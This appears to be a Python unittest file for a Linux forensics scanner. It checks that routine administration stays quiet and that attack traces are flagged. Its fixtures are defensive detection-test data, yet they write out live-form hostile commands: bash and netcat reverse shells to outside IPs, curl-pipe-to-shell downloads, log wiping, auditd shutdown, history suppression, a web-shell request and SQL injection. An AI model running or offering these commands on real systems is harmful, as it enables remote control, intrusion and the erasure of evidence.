"""Linux rules of the main tool: normal administration must not raise alarms, real attacks must."""
import os, sys, tempfile, unittest
from collections import defaultdict
from pathlib import Path
sys.path.insert(0, os.environ.get("FM_DIR") or os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import forensics_master_FINAL as M

def run(func, name, text, wrap=None):
    r = defaultdict(list); r["external_ips"] = set()
    p = Path(tempfile.mkdtemp()) / name; p.write_text(text)
    func({wrap: [str(p)]} if wrap else [str(p)], r)
    return r
def loud(r): return [(f["severity"], f["source"], f["desc"]) for k in ("critical", "high") for f in r[k]]

T = "2026-11-10T11:05:01.215953+05:30 host "
BENIGN = [
 (M.analyze_auth_logs, "auth.log", "\n".join(T + x for x in [
   "CRON[1]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)", "sudo: pam_unix(sudo:session): session opened for user root(uid=0) by bob(uid=1000)",
   "pkexec: pam_unix(polkit-1:session): session opened for user root(uid=0) by bob(uid=1000)", "useradd[9]: new user: name=clamav, UID=126, GID=130, home=/var/lib/clamav, shell=/bin/false",
   "sudo: bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/apt install nmap"]), None),
 (M.analyze_syslogs, "syslog", "\n".join(T + x for x in ["kernel:  ? __unmap_range+0x12", "kernel: loop: module loaded", "ollama[3]: cloud cache hydration failed", "containerd[2]: modprobe overlay skipped",
   "adduser[9]: Adding system user clamav", "rsync[4]: rsync -avz --exclude x src dst"]), None),
 (M.analyze_bash_history, ".bash_history", "sudo modprobe vboxdrv\nsudo chmod a+r /etc/apt/keyrings/docker.asc\nnohup ./elastic-agent run > /var/log/agent.log 2>&1 &\nsudo systemctl stop kafka-logger.service\n"
   "rsync -avz --exclude node_modules a b\nsudo systemctl restart rsyslog\nssh john@10.0.0.4\nnc -zv localhost 22\ncurl -s http://localhost/api | jq .\nsudo apt install netcat-openbsd\n", None),
 (M.analyze_passwd, "passwd", "root:x:0:0::/root:/bin/bash\nsync:x:4:65534:sync:/bin:/bin/sync\npostgres:x:120:120::/var/lib/postgresql:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n", None),
 (M.analyze_passwd, "group", "sudo:x:27:bob\n", None),
 (M.analyze_ssh_files, "sshd_config", "#PasswordAuthentication yes\n#PermitRootLogin yes\n# PermitEmptyPasswords yes\nX11Forwarding yes\n", None),
 (M.analyze_processes, "ps_aux.txt", "USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND\nbob 3942 0.0 0.0 149220 1856 ? Sl 10:39 0:00  \\_ /snap/firefox/1/crashhelper 3854 9 /tmp/ 11\n"
   "john 55 0.0 0.1 10 10 ? S 10:39 0:00 /usr/bin/python3 app.py --tmp /tmp/x\n", None),
 (M.analyze_systemd, "a.service", "ExecStart=/usr/bin/foo --tmpdir=/tmp/foo\n", None),
 (M.analyze_web_logs, "access.log", '1.2.3.4 - - [x] "GET /list?filesystem=1&page1=1 HTTP/1.1" 200 5\n', None),
 (M.analyze_filesystem_artifacts, "suid.txt", "/usr/bin/sudo\n/usr/bin/mount\n/usr/lib/openssh/ssh-keysign\n/snap/core22/1/usr/bin/su\n/usr/lib/virtualbox/VBoxHeadless\n", "SUID_FILES"),
 (M.analyze_filesystem_artifacts, "recent.txt", "1.0\t570\tbob\t664\t/tmp/work/a.py\n", "RECENT_FILES"),
]
ATTACK = [
 (M.analyze_auth_logs, "auth.log", "\n".join([T + "sshd[1]: Failed password for root from 45.9.148.3 port 1 ssh2"] * 60 + [T + x for x in [
   "sshd[1]: Accepted password for root from 45.9.148.3 port 2 ssh2", "useradd[9]: new user: name=evil, UID=1002, GID=1002, home=/home/evil, shell=/bin/bash", "usermod[9]: add 'evil' to group 'sudo'",
   "sudo: evil : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash -c bash -i >& /dev/tcp/45.9.148.3/4444 0>&1"]]), None, {"BRUTE_FORCE", "AUTH_ROOT", "AUTH_NEW_USER", "AUTH_PRIV_GROUP", "SUDO_MALICIOUS"}, 0),
 (M.analyze_syslogs, "syslog", T + "bash[4]: bash -i >& /dev/tcp/45.9.148.3/443 0>&1\n" + T + "kernel: diamorphine: loading out-of-tree module\n", None, {"SYSLOG_MALICIOUS", "ROOTKIT_SYSLOG"}, 0),
 (M.analyze_bash_history, ".bash_history", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\nnc -e /bin/sh 1.2.3.4 4444\nnc -lvnp 4444\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 1.2.3.4 9 >/tmp/f\ncurl -fsSL http://x/a.sh | bash\n"
   "wget -qO- http://x/a | sudo sh\npython3 -c 'import socket,subprocess'\necho aGk= | base64 -d | sh\nhistory -c\nrm -rf /var/log/*\n> /var/log/auth.log\ncat /dev/null > /var/log/wtmp\nsystemctl stop auditd\npkill rsyslogd\n"
   "./linpeas.sh\nhydra -l root ssh://10.0.0.1\nsudo usermod -aG sudo evil\nexport HISTFILE=/dev/null\nshred -u x\n", None, {"BASH_HIST"}, 19),
 (M.analyze_crontabs, "crontab", "* * * * * root curl -s http://x/m.sh | bash\n* * * * * root nc -e /bin/sh 1.2.3.4 1\n", None, {"CRONTAB_MALICIOUS"}, 0),
 (M.analyze_passwd, "passwd", "toor:x:0:0::/root:/bin/bash\nbin:x:2:2::/bin:/bin/bash\n", None, {"UID0", "SYS_USER_SHELL"}, 0),
 (M.analyze_ssh_files, "sshd_config", "PermitRootLogin yes\n  PermitEmptyPasswords yes\n", None, {"SSHD_CONFIG"}, 2),
 (M.analyze_processes, "ps_aux.txt", "root 9 0.0 0.1 1 1 ? S 10:39 0:00 /tmp/.x/miner -o pool\nroot 10 0.0 0.1 1 1 ? S 10:39 0:00 bash /dev/shm/a.sh\nroot 11 0.0 0.1 1 1 ? S 10:39 0:00 nc -e /bin/sh 1.2.3.4 1\n"
   "root 12 1 0 10:39 ? 00:00:00 /var/tmp/kworker\n", None, {"PROC_TEMP", "PROC_SUSP", "PROC_MALICIOUS_CMD"}, 5),
 (M.analyze_systemd, "a.service", "ExecStart=/bin/bash /tmp/x.sh\n", None, {"SYSTEMD_TEMP"}, 0),
 (M.analyze_web_logs, "access.log", '1.2.3.4 - - [x] "GET /up/s.php?cmd=whoami HTTP/1.1" 200 5\n1.2.3.4 - - [x] "GET /?id=1+UNION+SELECT+1 HTTP/1.1" 200 5\n', None, {"WEB_SHELL", "SQLI"}, 0),
 (M.analyze_filesystem_artifacts, "suid.txt", "/usr/bin/find\n/tmp/su\n-rwsr-xr-x 1 root root 1 Jan 1 10:00 /home/bob/rootbash\n", "SUID_FILES", {"SUID_UNUSUAL"}, 3),
 (M.analyze_filesystem_artifacts, "recent.txt", "1.0\t4\tbob\t755\t/tmp/a.sh\n1.0\t4\tbob\t644\t/dev/shm/x.py\n", "RECENT_FILES", {"RECENT_TEMP"}, 2),
]
class Rules(unittest.TestCase):
    def test_normal_administration_is_quiet(self):
        for f, n, t, w in BENIGN:
            with self.subTest(f.__name__ + " " + n): self.assertEqual(loud(run(f, n, t, w)), [])
    def test_attacks_are_reported(self):
        for f, n, t, w, want, least in ATTACK:
            with self.subTest(f.__name__ + " " + n):
                got = loud(run(f, n, t, w)); self.assertLessEqual(want, {x[1] for x in got}, got); self.assertGreaterEqual(len(got), least, got)
    def test_persistence_lines(self):
        for t in ('DIR="/tmp/$1"', 'if [ -d "/tmp/$ICE_DIR" ]; then', 'fn="$(mktemp /tmp/x.XXXX)" || return 1', "ExecStart=/usr/bin/foo --dir /tmp/a", "export TMPDIR=/tmp/me"):
            self.assertFalse(M.lin_line_runs_from_temp(t), t)
        for t in ("* * * * * root /tmp/a.sh", "*/5 * * * * /dev/shm/x", "@reboot /var/tmp/x", "@reboot bash /tmp/x", "ExecStart=/bin/bash /tmp/x.sh", "ExecStart=/tmp/x", "/tmp/evil.so", "export LD_PRELOAD=/tmp/e.so",
                  "nohup /tmp/x &", "cd / && /tmp/x", "if true; then /tmp/x; fi", ". /tmp/x", "* * * * * root sh -c '/tmp/x'", "/Users/Shared/x"):
            self.assertTrue(M.lin_line_runs_from_temp(t), t)
    def test_iso_time_is_read(self):
        r = run(M.analyze_auth_logs, "auth.log", T + "sshd[1]: Accepted password for root from 45.9.148.3 port 2 ssh2")
        self.assertEqual(r["critical"][0]["data"]["ts"], "2026-11-10 11:05:01")
if __name__ == "__main__": unittest.main()
